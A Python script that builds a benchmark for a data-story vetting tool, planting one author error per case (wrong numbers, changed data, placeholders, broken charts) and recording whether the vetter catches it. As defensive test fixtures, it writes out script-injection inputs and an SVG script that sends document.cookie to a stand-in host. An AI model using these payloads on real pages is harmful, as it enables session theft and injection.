"""The vetter benchmark: plant errors in correct stories, see what dstory says.

Four stories are drafted with `dstory.draft()` from small public datasets
(docs/evidence/data/, from Our World in Data); two more are one of them with an
extra scene, a matplotlib figure or a focus scene over one (#79). Each one builds and vets clean.
Then every case below plants ONE error an author could plausibly make: a
flipped direction, a transposed digit, a data row changed after the prose was
written, a placeholder left in, a label that runs off the chart. The case is
built and vetted like any story, and the verdict is recorded:

  blocked   the build refused, or `dstory vet` failed the story
  noted     the story built, and dstory told the author about it
  missed    dstory said nothing

Misses are published, not hidden: they are the to-do list.

Usage:
  uv run --extra prep python scripts/build_evidence.py            # rebuild docs/evidence/
  uv run --extra prep python scripts/build_evidence.py --refresh  # no browser: re-run the static cases, keep the
                                                                  # chart cases as the last full run recorded them
  uv run --extra prep python scripts/build_evidence.py --refresh --case blank-chart
                                                                  # the same, and run one chart case in a browser
  uv run --extra prep python scripts/build_evidence.py --static   # no browser: static cases only, print, write nothing
  uv run --extra prep python scripts/build_evidence.py --only flip-direction

tests/test_evidence.py re-runs the cases and fails when a verdict no longer
matches docs/evidence/results.json, so the page cannot go stale.
"""

from __future__ import annotations

import argparse
import copy
import html as html_mod
import json
import re
import shutil
import sys
import tempfile
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable, Optional

ROOT = Path(__file__).resolve().parent.parent
DOCS = ROOT / "docs" / "evidence"
DATA = DOCS / "data"
RESULTS = DOCS / "results.json"

OWID = "Our World in Data"
BASES: dict[str, dict[str, str]] = {
    "electricity": {
        "csv": "uk-electricity.csv", "title": "Britain quit coal in twelve years",
        "source": f"{OWID}, from Ember and the Energy Institute", "theme": "warm-print",
        "about": "Share of UK electricity by source, 2000 to 2024"},
    "co2": {
        "csv": "co2-per-person-2023.csv", "title": "An American emits 29 times what a Nigerian does",
        "source": f"{OWID}, from the Global Carbon Project", "theme": "minimal-light",
        "about": "CO2 emissions per person in eight countries, 2023"},
    "life": {
        "csv": "life-expectancy-g7.csv", "title": "Japan went from last to first",
        "source": f"{OWID}, from the UN and the Human Mortality Database", "theme": "editorial-noir",
        "about": "Life expectancy in the G7, 1960 and 2023"},
    "china": {
        "csv": "china-co2-per-person.csv", "title": "China's emissions per person tripled",
        "source": f"{OWID}, from the Global Carbon Project", "theme": "data-fi",
        "about": "China's CO2 emissions per person, 2000 to 2023"},
    # The electricity story again, with a matplotlib figure as its last scene:
    # the drawing on the figures page (docs/figures/), as matplotlib saved it.
    "figure": {
        "csv": "uk-electricity.csv", "title": "Wind took coal's place",
        "source": f"{OWID}, from Ember and the Energy Institute", "theme": "warm-print",
        "about": "The UK electricity story with a matplotlib figure as an extra scene",
        "figure": True},
    # And with a focus scene (#79): a camera over the chart on docs/focus/.
    "focus": {
        "csv": "uk-electricity.csv", "title": "Britain's power, up close",
        "source": f"{OWID}, from Ember and the Energy Institute", "theme": "warm-print",
        "about": "The UK electricity story with a focus scene over a matplotlib chart",
        "focus": True},
}
FIGURES = ROOT / "docs" / "figures" / "coal-to-wind" / "figures"
FIGURE_ID = "scene-figure"
FOCUS_DRAWINGS = ROOT / "docs" / "focus" / "britain-up-close" / "figures"
FOCUS_ID = "scene-focus"

GROUPS = [
    ("prose", "A number in the prose is wrong",
     "Someone edits a headline or a sentence in data.json. The data and the registered "
     "claims are untouched."),
    ("reported", "Wordings that got past the vetter once",
     "Each of these passed dstory vet with no word when a bug report found it (#70 to #73), "
     "or is a limit the closed-world number check (#75) names. They stay here so none can "
     "come back unseen."),
    ("data", "The data changed after the prose was written",
     "A refreshed export, a corrected row, a value fixed by hand. The prose still says "
     "what it said."),
    ("leftover", "Something is missing or left over",
     "Scaffold text, placeholders and missing credits that reach the reader."),
    ("unsafe", "The story data carries something unsafe",
     "data.json written by someone else: a teammate, an AI agent, a scraped config."),
    ("chart", "The page is broken or unreadable in the browser",
     "Errors only a real browser can see, at desktop, tablet and phone widths: a chart that "
     "does not draw or cannot be read, and text the page shows that data.json does not say."),
    ("focus", "A focus scene's camera misses",
     "A scene moves a camera over the author's picture, step by step. A step names a part "
     "the picture does not have, comes so close that the part is cut off, or lights up a "
     "part the camera is not on. Some of these need a browser to see."),
    ("figure", "A figure the author brought goes wrong",
     "A scene shows the author's own picture, here a matplotlib figure saved as SVG. The "
     "file can change after the build, carry something it should not, say something "
     "the data does not, or be unreadable where it is shown. Some of these need a "
     "browser to see."),
]


@dataclass
class Case:
    id: str
    group: str
    base: str
    error: str                                  # what the author did, in plain words
    apply: Callable[["Ctx"], None]
    browser: bool = False                       # only a browser can judge it
    after_build: Optional[Callable[[Path], None]] = None   # edit the project, then vet again


@dataclass
class Ctx:
    story: dict[str, Any]
    scenes: dict[str, str]
    before: str = ""
    after: str = ""
    extra: dict[str, Any] = field(default_factory=dict)

    def scene(self, sid: str) -> dict[str, Any]:
        return next(s for s in self.story["scenes"] if s["id"] == sid)

    def claim(self, cid: str) -> dict[str, Any]:
        return next(c for c in self.story["claims"] if c["id"] == cid)

    def dataset(self, name: str) -> list[dict[str, Any]]:
        return self.story["datasets"][name]

    def show(self, before: str, after: str) -> None:
        self.before, self.after = before, after

    def edit_prose(self, sid: str, old: str, new: str) -> None:
        """Change reader-facing text in one scene; claims stay as registered."""
        s, hit = self.scene(sid), None
        holders = [s] + list(s.get("steps") or [])
        for h in holders:
            for k in ("headline", "commentary", "alt"):
                if isinstance(h.get(k), str) and old in h[k] and hit is None:
                    hit = (h, k)
        if hit is None:
            raise KeyError(f"{old!r} not in scene {sid!r}")
        h, k = hit
        self.show(h[k], h[k].replace(old, new))
        h[k] = h[k].replace(old, new)

    def replace_everywhere(self, old: str, new: str) -> None:
        """Find-and-replace across data.json: prose and claim text alike."""
        seen: list[str] = []

        def walk(o: Any) -> Any:
            if isinstance(o, dict):
                return {k: (v if k == "datasets" else walk(v)) for k, v in o.items()}
            if isinstance(o, list):
                return [walk(v) for v in o]
            if isinstance(o, str) and old in o:
                seen.append(o)
                return o.replace(old, new)
            return o
        self.story.update(walk(self.story))
        if not seen:
            raise KeyError(f"{old!r} not in the story")
        self.show(seen[0], seen[0].replace(old, new))

    def inject_js(self, sid: str, code: str) -> None:
        """Add code at the end of a scene's draw function."""
        js = self.scenes[sid]
        end = js.rindex("});")
        tail = js.rfind("return null;", 0, end)          # recipes end with `return null;`
        i = tail if tail != -1 and not js[tail + len("return null;"):end].strip() else end
        self.scenes[sid] = js[:i] + code + "\n  " + js[i:]


# ---------------------------------------------------------------- the cases

def _set_row(ctx: Ctx, dataset: str, where: dict[str, Any], col: str, new: Any) -> None:
    rows = [r for r in ctx.dataset(dataset) if all(str(r.get(k)) == str(v) for k, v in where.items())]
    if len(rows) != 1:
        raise KeyError(f"{where} matches {len(rows)} rows")
    what = ", ".join(str(v) for v in where.values())
    ctx.show(f"{what}: {col} = {rows[0][col]}", f"{what}: {col} = {new}")
    rows[0][col] = new


def c_flip(ctx):      ctx.edit_prose("scene-trend", "fell 8.9 points", "rose 8.9 points")
def c_transposed(ctx): ctx.edit_prose("scene-shift", "fell 31 points", "fell 13 points")
def c_unit(ctx):      ctx.edit_prose("scene-shift", "fell 31 points", "fell 31%")
def c_multiple(ctx):  ctx.edit_prose("scene-trend", "tripled", "quintupled")
def c_fold(ctx):      ctx.edit_prose("scene-rank", "29-fold", "92-fold")
def c_hedge(ctx):     ctx.edit_prose("scene-trend", "tripled", "more than quadrupled")
def c_x_before(ctx):  ctx.edit_prose("scene-trend", "tripled", "grew x5")
def c_septupled(ctx): ctx.edit_prose("scene-trend", "tripled", "septupled")
def c_fold_down(ctx): ctx.edit_prose("scene-trend", "tripled", "fell 3-fold")
def c_sixth(ctx):     ctx.edit_prose("scene-trend", "tripled", "fell to a sixth of its 2000 level")
def c_spelled(ctx):   ctx.edit_prose("scene-shift", "rose 25%", "rose fifty percent")
def c_second(ctx):    ctx.edit_prose("scene-trend", "rose 17% from 2002", "rose 71% from 2002")
def c_base(ctx):      ctx.edit_prose("scene-shift", "it rose 14%", "it is now double its 1960 level")
def c_higher(ctx):    ctx.edit_prose("scene-shift", "it rose 14%", "it is 41% higher")
def c_level(ctx):     ctx.replace_everywhere("at 0.50", "at 5.0")
def c_claimtext(ctx): ctx.replace_everywhere("fell 31 points", "fell 13 points")
def c_year(ctx):      ctx.edit_prose("scene-trend", "between 2000 and 2024", "between 2010 and 2024")
def c_peak(ctx):      ctx.edit_prose("scene-trend", "It peaked in 2010", "It peaked in 2016")
def c_entity(ctx):    ctx.edit_prose("scene-shift", "Japan rose 25%", "Italy rose 25%")
def c_leader(ctx):    ctx.edit_prose("scene-rank", "United States leads", "China leads")
def c_alt(ctx):       ctx.edit_prose("scene-trend", "to 8.7", "to 18.7")


def c_rounded(ctx):   ctx.edit_prose("scene-trend", "rose 17% from 2002", "rose nearly 25% from 2002")
def c_lowest(ctx):    ctx.replace_everywhere("Nigeria has the lowest", "India has the lowest")
def c_unit_word(ctx): ctx.edit_prose("scene-rank", "lowest tonnes co2 per person", "lowest kilograms of CO2 per person")


def c_story_title(ctx):
    ctx.show(f"title: {ctx.story['meta']['title']}", "title: China's emissions per person quadrupled")
    ctx.story["meta"]["title"] = "China's emissions per person quadrupled"


def _add_sentence(ctx, sid: str, sentence: str) -> None:
    s = ctx.scene(sid)
    before = s.get("commentary") or ""
    ctx.show(before or "(no commentary)", (before + " " + sentence).strip())
    s["commentary"] = (before + " " + sentence).strip()


# Numbers with no change word near them: only the closed-world check (#75) sees these.
def c_unsourced(ctx): _add_sentence(ctx, "scene-trend", "Some 2,700 coal plants opened in that time.")
def c_alt_level(ctx): ctx.edit_prose("scene-rank", "highest at 14.3", "highest at 41.3")
def c_period(ctx):    ctx.edit_prose("scene-trend", "from 2000 to 2023", "from 1990 to 2023")
def c_count(ctx):     _add_sentence(ctx, "scene-shift", "All 9 countries gained.")
def c_stretch(ctx):   _add_sentence(ctx, "scene-trend", "It took 40 years.")


# The same check in a story that is not in English (#82): "18,7" is one number.
def c_decimal_comma(ctx):
    ctx.story["meta"]["lang"] = "de"
    _add_sentence(ctx, "scene-trend", "Der Wert stieg von 2,9 auf 18,7 Tonnen pro Kopf.")


def c_unclaimed(ctx):
    s = ctx.scene("scene-panels")
    ctx.show(s["commentary"], s["commentary"] + " Wind's share doubled.")
    s["commentary"] += " Wind's share doubled."


# A typo in a claim's `scene` unties it without a word; then the headline
# it used to check is edited (#89).
def c_claim_scene_typo(ctx):
    for c in ctx.story["claims"]:
        if c.get("scene") == "scene-trend":
            c["scene"] = "scene-trned"
    ctx.edit_prose("scene-trend", "tripled", "quintupled")


# Wordings from bug reports (#70 to #73) and the limits #75 names (#75, milestone 3).
def c_plummeted(ctx): ctx.edit_prose("scene-shift", "Japan rose 25%", "Japan plummeted 25%")
def c_surged(ctx):    ctx.edit_prose("scene-trend", "rose 17% from 2002", "surged 71% from 2002")
def c_signed(ctx):    ctx.edit_prose("scene-shift", "it rose 14%", "+41%")
def c_doubling(ctx):  ctx.edit_prose("scene-trend", "Tonnes per person tripled",
                                     "A doubling of tonnes per person")
def c_pct_of(ctx):    ctx.edit_prose("scene-trend", "tripled between 2000 and 2023",
                                     "is now 500% of its 2000 level")
def c_grew_to(ctx):   ctx.edit_prose("scene-trend", "tripled between 2000 and 2023",
                                     "grew to five times its 2000 level")
def c_what_it_was(ctx): ctx.edit_prose("scene-trend", "tripled between 2000 and 2023",
                                       "is five times what it was in 2000")


def c_no_scene(ctx):
    # README's first compute_claim example has no scene=: nothing ties the
    # claims to the headline they state (#71). Then the headline is edited.
    # Each claim still names its dataset, as compute_claim(dataset=...) writes.
    for c in ctx.story["claims"]:
        sid = c.pop("scene", None)
        if sid and isinstance(c.get("from"), dict):
            c["from"].setdefault("dataset", ctx.scene(sid)["dataset"])
    ctx.edit_prose("scene-trend", "tripled", "quintupled")


def c_year_inside(ctx): ctx.edit_prose("scene-trend", "came in 2003", "came in 2005")
def c_year_both(ctx):   ctx.replace_everywhere("came in 2003", "came in 2005")
def c_bare_level(ctx):  ctx.edit_prose("scene-shift", "between 1960 and 2023,",
                                       "between 1960 and 2023, to 94 years,")


def c_year_like(ctx):
    s = ctx.scene("scene-trend")
    add = " Some 1500 coal plants opened in those years."
    ctx.show(s["commentary"], s["commentary"] + add)
    s["commentary"] += add


def c_row(ctx):       _set_row(ctx, "shift", {"source": "Coal"}, "end", 7.0)
def c_rank(ctx):      _set_row(ctx, "shift", {"country": "Italy"}, "end", 93.7)
def c_tie(ctx):       _set_row(ctx, "rank", {"country": "India"}, "tonnes_co2_per_person", 0.5)


def c_value(ctx):
    c = ctx.claim("c-trend")
    ctx.show(f"claim c-trend: value = {c['value']:.1f}", "claim c-trend: value = 300.0")
    c["value"] = 300.0


def c_row_gone(ctx):
    rows = ctx.dataset("rank")
    ctx.show("8 countries, Nigeria lowest", "the Nigeria row is deleted")
    rows[:] = [r for r in rows if r.get("country") != "Nigeria"]


def c_stale_bundle(ctx):
    ctx.show("dist/story.html built from data.json",
             "data.json edited afterwards (a claim reworded), story.html not rebuilt")


def _stale_edit(project: Path) -> None:
    p = project / "data.json"
    d = json.loads(p.read_text(encoding="utf-8"))
    d["claims"][0]["text"] = d["claims"][0]["text"].replace("tripled", "grew threefold")
    p.write_text(json.dumps(d, indent=2), encoding="utf-8")


def c_title(ctx):
    ctx.show(f"title: {ctx.story['meta']['title']}", "title: Untitled story")
    ctx.story["meta"]["title"] = "Untitled story"


def c_todo(ctx):
    s = ctx.scene("scene-trend")
    ctx.show(s["commentary"], "TODO: write this up.")
    s["commentary"] = "TODO: write this up."


def c_lorem(ctx):
    st = ctx.scene("scene-rank")["steps"][1]
    ctx.show(st["commentary"], "Lorem ipsum dolor sit amet.")
    st["commentary"] = "Lorem ipsum dolor sit amet."


def c_slot(ctx):
    s = ctx.scene("scene-shift")
    ctx.show(s["commentary"], "{country} changed least: it rose {pct}%.")
    s["commentary"] = "{country} changed least: it rose {pct}%."


def c_nosource(ctx):
    ctx.show(f"source: {ctx.story['meta']['sources'][0]['name']}", "no source anywhere")
    ctx.story["meta"]["sources"] = []
    for s in ctx.story["scenes"]:
        s.pop("source_line", None)


def c_noalt(ctx):
    s = ctx.scene("scene-trend")
    ctx.show(f"alt: {s['alt']}", "no alt text")
    s.pop("alt")


def c_lang(ctx):
    ctx.show('lang: "en"', 'lang: "en\\"><script>alert(1)</script>"')
    ctx.story["meta"]["lang"] = 'en"><script>alert(1)</script>'


def c_jsurl(ctx):
    ctx.show("source url: https://ourworldindata.org", "source url: javascript:alert(document.cookie)")
    ctx.story["meta"]["sources"][0]["url"] = "javascript:alert(document.cookie)"


def c_css(ctx):
    ctx.show("no extra_css", 'extra_css: "</style><script>alert(1)</script>"')
    ctx.story["extra_css"] = "</style><script>alert(1)</script>"


def c_step_behind(ctx):
    # How every stepped scene looked on a phone before 0.19 (#135).
    ctx.show("on a phone, each step's text passes over the pinned chart",
             "on a phone, each step's text goes behind the chart as its turn comes")
    ctx.story["extra_css"] = (
        "@media (max-width: 720px) { .scene--scrolly .scene__graphic "
        "{ height: 60vh !important; top: 18vh !important; } "
        ".scene--scrolly .step { z-index: auto !important; position: static !important; } }")


def c_email(ctx):
    s = ctx.scene("scene-rank")
    ctx.show(f"source line: {s.get('source_line')}", "source line: export by jane.doe@example.org")
    s["source_line"] = "Export by jane.doe@example.org"


def c_throw(ctx):
    js = ctx.scenes["scene-trend"]
    ctx.show("d3.select(mount)", "d3.selectt(mount)   (a typo in the scene script)")
    ctx.scenes["scene-trend"] = js.replace("d3.select(mount)", "d3.selectt(mount)", 1)


def c_column(ctx):
    cfg = ctx.scene("scene-trend").setdefault("config", {})
    y = cfg.get("y", "value")
    ctx.show(f'config y: "{y}"', f'config y: "{y}s"   (a column that does not exist)')
    cfg["y"] = y + "s"


def c_tiny(ctx):
    js = ctx.scenes["scene-trend"]
    ctx.show("the current line-reveal recipe", "a copy from before 0.15.13 (fixed 720-unit drawing)")
    ctx.scenes["scene-trend"] = js.replace("fitWidth(720, 260)", "720")
    assert ctx.scenes["scene-trend"] != js


def c_offchart(ctx):
    ctx.show("the recipe as shipped",
             'an annotation added at a fixed x past the right edge: "Record low for coal"')
    ctx.inject_js("scene-trend",
                  'd3.select(mount).select("svg").append("text").attr("x", 700).attr("y", 60)'
                  '.attr("font-size", 12).text("Record low for coal since records began");')


def c_proof_list(ctx):
    # A page script, or a theme's CSS, that drops the list of checked numbers
    # from the end of the story (#76, milestone 2).
    ctx.show("the list of checked numbers at the end of the story",
             "a page script that removes it")
    ctx.inject_js("scene-trend", 'setTimeout(() => document.querySelector('
                  '"details.receipts-index")?.remove(), 300);')


def c_no_scenes(ctx):
    # What `dstory draft` wrote for hourly data before #129, and the vetter
    # passed (#130): a title and a sources list.
    n = len(ctx.story["scenes"])
    ctx.show("the story's scene and its chart" if n == 1 else f"the story's {n} scenes and charts",
             "every scene removed: a title and a sources list")
    ctx.story["scenes"], ctx.story["claims"] = [], []


def _vendor_failed(project: Path) -> None:
    """The file `--vendor` writes when the CDN refuses every download: it is
    marked as built to work offline, and its chart libraries are still CDN
    links (#131). Simulated from the ordinary build, which loads them from
    the CDN, so the case needs no network and no failing CDN."""
    from dstory.bundle import VENDOR_MARKER
    out = project / "dist" / "story.html"
    html = out.read_text(encoding="utf-8")
    assert 'src="https://cdn.jsdelivr.net/npm/d3@7"' in html and VENDOR_MARKER not in html
    out.write_text(html.replace("<head>", "<head>\n  " + VENDOR_MARKER, 1), encoding="utf-8",
                   newline="\n")


def c_vendor_failed(ctx):
    ctx.show("built with --vendor: d3 and scrollama inside the file, so it opens offline",
             "the same build with the CDN refusing downloads: both left as CDN links")


def c_overlap(ctx):
    ctx.show("the recipe as shipped", "two annotations added at the same spot")
    ctx.inject_js("scene-trend",
                  'const sv = d3.select(mount).select("svg");'
                  'sv.append("text").attr("x", 200).attr("y", 120).attr("font-size", 12).text("Joined the WTO");'
                  'sv.append("text").attr("x", 204).attr("y", 122).attr("font-size", 12).text("Financial crisis");')


def c_contrast(ctx):
    ctx.show("theme text colour", "extra_css sets chart text to pale beige on a cream page")
    ctx.story["extra_css"] = "svg text { fill: #e8e2d6 !important; }"


def c_faded_labels(ctx):
    """What slope-chart did up to 0.16.1 (#90): the vetter read a label's
    colour as if it were opaque, so this passed."""
    js = ctx.scenes["scene-shift"]
    ctx.show("the current slope-chart recipe",
             "a copy from before 0.17.0: the labels of the sources that are not highlighted "
             "are drawn at 55% opacity")
    old = (js.replace('.attr("font-weight", d => highlight.size && lit(d) ? 600 : 400)',
                      '.attr("opacity", emphasis)')
             .replace('.duration(300).attr("opacity", 1);', '.duration(300).attr("opacity", emphasis);'))
    assert old.count('.attr("opacity", emphasis)') == js.count('.attr("opacity", emphasis)') + 2
    ctx.scenes["scene-shift"] = old


def c_faded_annotation(ctx):
    ctx.show("the recipe as shipped",
             'an annotation added to the chart at 30% opacity: "Joined the WTO in 2001"')
    ctx.inject_js("scene-trend",
                  'd3.select(mount).select("svg").append("text").attr("class", "annotation")'
                  '.attr("x", 150).attr("y", 30).attr("opacity", 0.3).text("Joined the WTO in 2001");')


def c_label_in_bar(ctx):
    """Up to 0.17.0 every label was read against the chart's background, where
    this one is dark on light and passed (#95)."""
    ctx.show("the recipe as shipped",
             'a dark blue bar added to the chart, with its label in near-black on it: '
             '"Joined the WTO in 2001"')
    ctx.inject_js("scene-trend",
                  'const sv = d3.select(mount).select("svg");'
                  'sv.append("rect").attr("x", 120).attr("y", 12).attr("width", 220).attr("height", 30)'
                  '.attr("fill", "#123a6b");'
                  'sv.append("text").attr("x", 132).attr("y", 32).attr("font-size", 13)'
                  '.attr("fill", "#1a1a1a").text("Joined the WTO in 2001");')


def c_squeeze(ctx):
    ctx.show("chart at its natural height", "extra_css squeezes every chart to 28px tall")
    ctx.story["extra_css"] = "[data-mount] svg { height: 28px !important; }"


def c_wide(ctx):
    ctx.show("the chart drawn at its column's width",
             "the chart set to a fixed 900 px, the habit of most D3 examples")
    ctx.inject_js("scene-trend",
                  'd3.select(mount).select("svg").attr("width", 900)'
                  '.style("width", "900px").style("max-width", "none");')


def c_blank(ctx):
    ctx.show("the scene script draws the chart", "the scene script returns before drawing")
    js = ctx.scenes["scene-trend"]
    i = js.index("{", js.index("function draw(")) + 1
    ctx.scenes["scene-trend"] = js[:i] + "\n  return;\n" + js[i:]


def c_dom_number(ctx):
    """data.json, the claims and the scene text all still say "tripled": no
    static check can see this. The receipt for the claim has nothing to
    attach to, because the page no longer says what the claim states."""
    headline = ctx.scene("scene-trend")["headline"]
    assert "tripled" in headline
    ctx.show(headline, headline.replace("tripled", "quintupled")
             + "   (a line in the scene script rewrites the headline in the browser; "
               "data.json is untouched)")
    ctx.inject_js("scene-trend",
                  'const h2 = document.querySelector("#scene-trend h2");'
                  'if (h2) h2.textContent = h2.textContent.replace("tripled", "quintupled");')


def figure_scene() -> dict[str, Any]:
    """The extra scene of the "figure" story: the drawing as matplotlib saved
    it, and the narrow one it drew for phones."""
    return {"id": FIGURE_ID, "kind": "simple", "headline": "Wind passed coal in 2016",
            "figure": {"src": str(FIGURES / "crossing.svg"),
                       "narrow": str(FIGURES / "crossing.narrow.svg")},
            "alt": "Line chart of coal's and wind's share of UK electricity from 2000 to 2024. "
                   "Coal drops to almost nothing. Wind climbs, and passes coal in 2016.",
            "source_line": f"Source: {OWID}, from Ember and the Energy Institute."}


def focus_scene() -> dict[str, Any]:
    """The extra scene of the "focus" story: four steps over the chart on
    docs/focus/, as matplotlib drew it, with its drawing for phones."""
    return {"id": FOCUS_ID, "kind": "focus", "headline": "Twenty-five years of Britain's electricity",
            "figure": {"src": str(FOCUS_DRAWINGS / "mix.svg"),
                       "narrow": str(FOCUS_DRAWINGS / "mix.narrow.svg")},
            "alt": "Line chart of the shares of UK electricity from gas, coal, nuclear, wind and "
                   "solar, 2000 to 2024. Coal peaks in 2012 and falls to almost nothing. Wind "
                   "passes it in 2016.",
            "source_line": f"Source: {OWID}, from Ember and the Energy Institute.",
            "steps": [
                {"headline": "Coal peaked in 2012", "zoom_to": "#coal-peak", "highlight": "#coal"},
                {"headline": "Wind passed coal in 2016", "zoom_to": "#crossing",
                 "highlight": ["#coal", "#wind"]},
                {"headline": "By 2024 coal was nearly gone", "zoom_to": "#coal-end",
                 "highlight": "#coal"},
                {"headline": "Wind took coal's place", "scale": 1, "highlight": ["#wind", "#gas"]},
            ]}


def _focus_step(ctx, i: int) -> dict[str, Any]:
    return ctx.scene(FOCUS_ID)["steps"][i]


def c_focus_misspelled(ctx):
    ctx.show('step 2 highlights ["#coal", "#wind"]', 'step 2 highlights ["#coal", "#wnid"]')
    _focus_step(ctx, 1)["highlight"] = ["#coal", "#wnid"]


def c_focus_phone(ctx):
    ctx.show('both drawings have the box gid="crossing" that step 2 zooms to',
             "the drawing for phones has it as gid=\"cross\"")
    d = Path(ctx.extra["dir"])
    d.mkdir(parents=True, exist_ok=True)
    narrow = (FOCUS_DRAWINGS / "mix.narrow.svg").read_text(encoding="utf-8")
    assert 'id="crossing"' in narrow
    (d / "mix.narrow.svg").write_text(narrow.replace('id="crossing"', 'id="cross"'),
                                      encoding="utf-8", newline="\n")
    ctx.scene(FOCUS_ID)["figure"]["narrow"] = str(d / "mix.narrow.svg")


def c_focus_close(ctx):
    ctx.show('step 1 zooms to "#coal-peak", and the camera fits it',
             'step 1 also sets "scale": 12')
    _focus_step(ctx, 0)["scale"] = 12


def c_focus_unseen(ctx):
    ctx.show('step 3 zooms to coal near zero in 2024 and highlights "#coal"',
             'step 3 highlights "#gas", far above the frame')
    _focus_step(ctx, 2)["highlight"] = "#gas"


def _edit_figure(ctx, edit: Callable[[str], str]) -> None:
    """Point the scene at edited copies of both drawings."""
    d = Path(ctx.extra["dir"])
    d.mkdir(parents=True, exist_ok=True)
    spec = {}
    for key, name in (("src", "crossing.svg"), ("narrow", "crossing.narrow.svg")):
        svg = (FIGURES / name).read_text(encoding="utf-8")
        new = edit(svg)
        assert new != svg, name
        (d / name).write_text(new, encoding="utf-8", newline="\n")
        spec[key] = str(d / name)
    ctx.scene(FIGURE_ID)["figure"] = spec


def c_fig_redrawn(ctx):
    ctx.show("dist/story.html built with the figure as drawn",
             "the figure file drawn again afterwards (its note moved to 2014), story.html not rebuilt")


def _redraw(project: Path) -> None:
    p = project / "figures" / f"{FIGURE_ID}.svg"
    s = p.read_text(encoding="utf-8")
    assert "2016: wind passes coal" in s
    p.write_text(s.replace("2016: wind passes coal", "2014: wind passes coal"), encoding="utf-8")


def c_fig_noalt(ctx):
    s = ctx.scene(FIGURE_ID)
    ctx.show(f"alt: {s['alt']}", "alt: (none)")
    del s["alt"]


def c_fig_script(ctx):
    ctx.show("the figure as matplotlib saved it",
             'the same file with an onload handler and <script>fetch("https://example.org/c?" '
             "+ document.cookie)</script> added")
    _edit_figure(ctx, lambda svg: svg.replace("<svg ", '<svg onload="track()" ', 1).replace(
        "</svg>", '<script>fetch("https://example.org/c?" + document.cookie)</script></svg>'))


def c_fig_outlines(ctx):
    ctx.show("labels saved as text (svg.fonttype: none, which build() sets)",
             "the figure saved by hand with matplotlib's default: every label is an outline, not text")
    _edit_figure(ctx, lambda svg: re.sub(r"<text\b[^>]*>[^<]*</text>",
                                         '<path d="M 0 0 L 4 0 L 4 6 L 0 6 z"/>', svg))


def c_fig_annotation(ctx):
    ctx.show('the note inside the figure: "2016: wind passes coal"',
             'the note typed as "2014: wind passes coal" (the data and the headline say 2016)')
    _edit_figure(ctx, lambda svg: svg.replace("2016: wind passes coal", "2014: wind passes coal"))


def c_fig_never(ctx):
    ctx.show("no scene script: dstory shows the figure itself",
             "a scene script is added for the scene, and it never calls "
             "window.STORY.figure(mount, scene)")
    ctx.scenes[FIGURE_ID] = (f'window.STORY.register("{FIGURE_ID}", (mount, data, scene) => {{\n'
                             "  return null;\n});\n")


def c_fig_tiny(ctx):
    ctx.show("two drawings: 7 inches wide, and 4.2 inches for phones",
             "only the 7-inch drawing, as a file (no narrow drawing)")
    ctx.scene(FIGURE_ID)["figure"] = str(FIGURES / "crossing.svg")


def c_fig_pale(ctx):
    ctx.show("restyled to the theme (the default)",
             '"restyle": false: shown as drawn, matplotlib\'s default orange line on white')
    ctx.scene(FIGURE_ID)["restyle"] = False


CASES: list[Case] = [
    # --- a number in the prose is wrong
    Case("flip-direction", "prose", "electricity", "Direction flipped in a headline", c_flip),
    Case("transposed-digits", "prose", "electricity", "Two digits swapped in a headline", c_transposed),
    Case("points-as-percent", "prose", "electricity", "Percentage points written as percent", c_unit),
    Case("wrong-multiple", "prose", "china", "\"Tripled\" edited to \"quintupled\"", c_multiple),
    Case("wrong-fold", "prose", "co2", "Digits swapped in a multiple", c_fold),
    Case("overstated-hedge", "prose", "china", "A hedge that overstates", c_hedge),
    Case("multiple-x-first", "prose", "china", "A multiple written \"x5\", sign first", c_x_before),
    Case("multiple-past-five", "prose", "china", "\"Tripled\" edited to \"septupled\"", c_septupled),
    Case("fold-wrong-way", "prose", "china", "A rise written as \"fell 3-fold\"", c_fold_down),
    Case("fraction-of-base", "prose", "china", "A rise written as \"a sixth of its 2000 level\"",
         c_sixth),
    Case("spelled-out", "prose", "life", "A wrong percent, spelled out", c_spelled),
    Case("second-number", "prose", "china", "The second number in a scene is wrong", c_second),
    Case("double-its-level", "prose", "life", "A false multiple of an earlier level", c_base),
    Case("percent-higher", "prose", "life", "A wrong \"N% higher\"", c_higher),
    Case("level-find-replace", "prose", "co2", "A level changed by find-and-replace (prose and claim text)", c_level),
    Case("claim-text-and-prose", "prose", "electricity",
         "A change edited by find-and-replace (prose and claim text)", c_claimtext),
    Case("rounded-too-far", "prose", "china", "A number rounded up past the truth", c_rounded),
    Case("unclaimed-scene", "prose", "electricity", "A false change added to a scene with no claim", c_unclaimed),
    Case("claim-scene-typo", "prose", "china",
         "A typo in a claim's scene id unties it, then the headline is edited", c_claim_scene_typo),
    Case("wrong-entity", "prose", "life", "The right number, pinned on the wrong country", c_entity),
    Case("wrong-leader", "prose", "co2", "The wrong country named as the leader", c_leader),
    Case("wrong-lowest", "prose", "co2",
         "The wrong country named as the lowest (prose and claim text)", c_lowest),
    Case("wrong-number-in-title", "prose", "china", "A false multiple in the story's title", c_story_title),
    Case("wrong-unit", "prose", "co2", "The wrong unit written in a step", c_unit_word),
    Case("wrong-start-year", "prose", "electricity", "The wrong start year", c_year),
    Case("wrong-peak-year", "prose", "electricity", "The wrong peak year", c_peak),
    Case("wrong-level-in-alt", "prose", "china", "A wrong level in the chart's alt text", c_alt),
    Case("unsourced-number", "prose", "china", "A figure from nowhere added to the commentary", c_unsourced),
    Case("wrong-level-no-change-word", "prose", "co2",
         "Two digits swapped in a level, with no \"rose\" or \"fell\" near it", c_alt_level),
    Case("wrong-period", "prose", "china", "The alt text gives a period the data does not cover", c_period),
    Case("wrong-count", "prose", "life", "The wrong number of countries", c_count),
    Case("wrong-stretch", "prose", "china", "A stretch of time longer than the data", c_stretch),
    Case("wrong-decimal-comma", "prose", "china",
         "A wrong level in a German story, written with a decimal comma", c_decimal_comma),
    # --- wordings that got past the vetter once (#75, milestone 3)
    Case("strong-verb-flip", "reported", "life",
         "A flipped direction, with a strong verb: \"plummeted\" (#70)", c_plummeted),
    Case("strong-verb-size", "reported", "china",
         "A wrong size, with a strong verb: \"surged\" (#70)", c_surged),
    Case("signed-percent", "reported", "life", "A wrong signed percent: \"+41%\" (#70)", c_signed),
    Case("doubling", "reported", "china", "A false multiple as a noun: \"a doubling\" (#70)",
         c_doubling),
    Case("claims-without-scene", "reported", "china",
         "Claims registered with no scene, then the headline is edited (#71)", c_no_scene),
    Case("percent-of-level", "reported", "china",
         "A false multiple as a percent of an earlier level (#72)", c_pct_of),
    Case("grew-to-times", "reported", "china",
